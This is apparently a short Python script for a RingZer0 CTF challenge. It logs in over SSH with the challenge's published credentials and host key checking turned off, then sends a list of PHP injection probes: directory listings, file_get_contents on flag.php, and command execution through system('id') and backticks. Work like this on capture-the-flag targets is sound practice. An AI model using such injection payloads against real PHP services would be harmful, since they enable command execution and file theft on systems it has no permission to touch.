#!/usr/bin/env python3
import pexpect
import sys

HOST = "challenges.ringzer0ctf.com"
PORT = 10223
USER = "level1"
PASSWORD = "level1"

tests = [
    "",
    "1+1",
    "phpversion()",
    "getcwd()",
    "scandir('.')",
    "glob('*')",
    "file_get_contents('flag.php')",
    "file_get_contents('/home/level1/flag.php')",
    "system('id')",
    "`id`",
]


def read_until_prompt(child):
    idx = child.expect([r"> ", r"\$ ", r"# ", pexpect.EOF, pexpect.TIMEOUT], timeout=5)
    return child.before, idx


def main():
    cmd = (
        f"ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null "
        f"-o PreferredAuthentications=password -p {PORT} {USER}@{HOST}"
    )
    child = pexpect.spawn(cmd, encoding="utf-8", timeout=15)
    child.logfile_read = sys.stdout
    idx = child.expect([r"password:", r"yes/no", pexpect.EOF, pexpect.TIMEOUT])
    if idx == 1:
        child.sendline("yes")
        child.expect("password:")
    elif idx != 0:
        print(f"\n[!] no password prompt idx={idx}")
        return 2
    child.sendline(PASSWORD)
    read_until_prompt(child)
    for payload in tests:
        print(f"\n===PAYLOAD {payload!r}===")
        child.sendline(payload)
        read_until_prompt(child)
    child.sendline("exit")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
